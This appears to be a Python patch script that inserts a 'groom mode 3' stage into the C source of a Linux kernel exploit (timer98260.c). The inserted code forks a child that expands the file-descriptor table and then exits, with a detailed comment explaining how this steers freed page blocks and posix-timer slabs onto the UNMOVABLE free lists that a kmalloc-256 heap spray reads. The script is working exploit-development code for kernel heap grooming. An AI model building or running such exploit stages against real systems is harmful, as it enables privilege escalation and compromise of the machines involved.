p = r"work\timer-98260\src\timer98260.c"
s = open(p, encoding='utf-8', newline='').read()

anchor = (
    "    for (i = 0; i < 3; i++) {\r\n"
    "        if (dup2(0, targets[i]) < 0)\r\n"
    "            break;\r\n"
    "        g_groom_marks++;\r\n"
    "    }\r\n"
    '    logf_("  groom: fdtable expanded x%d (order-4/5/6 UNMOVABLE steals)\\n",\r\n'
    "          g_groom_marks);\r\n"
)
assert anchor in s, "anchor missing"
assert "groom3: forked fdtable" not in s, "already patched"

repl = (
    "    if (enable >= 3) {\r\n"
    "        /* mode 3: do the expansion in a *child* and let it exit, so the\r\n"
    "         * order-4/5/6 arrays are freed again.  Holding them in this process\r\n"
    "         * (mode 1) keeps the relabelled pageblocks pinned, which is why the\r\n"
    "         * posix cache never grew into one: the point is that the freed\r\n"
    "         * high-order block lands on free_area[N][UNMOVABLE] (its pageblock was\r\n"
    "         * relabelled by the whole-block steal), and the next burst of order-1\r\n"
    "         * slab allocations then splits *that* block.  The posix slabs are then\r\n"
    "         * born in an UNMOVABLE pageblock, so their discard returns to\r\n"
    "         * free_area[1][UNMOVABLE] -- the list the kmalloc-256 spray reads. */\r\n"
    "        pid_t c = fork();\r\n"
    "        if (c == 0) {\r\n"
    "            for (i = 0; i < 3; i++)\r\n"
    "                if (dup2(0, targets[i]) < 0)\r\n"
    "                    break;\r\n"
    "            _exit(0);\r\n"
    "        }\r\n"
    "        if (c > 0) {\r\n"
    "            int st = 0;\r\n"
    "            waitpid(c, &st, 0);\r\n"
    "            g_groom_marks = 3;\r\n"
    "        }\r\n"
    '        logf_("  groom3: forked fdtable expansion, arrays released "\r\n'
    '              "(order-4/5/6 -> UNMOVABLE lists)\\n");\r\n'
    "        return;\r\n"
    "    }\r\n"
) + anchor

s = s.replace(anchor, repl, 1)
open(p, 'w', encoding='utf-8', newline='').write(s)
print("patched groom mode 3")
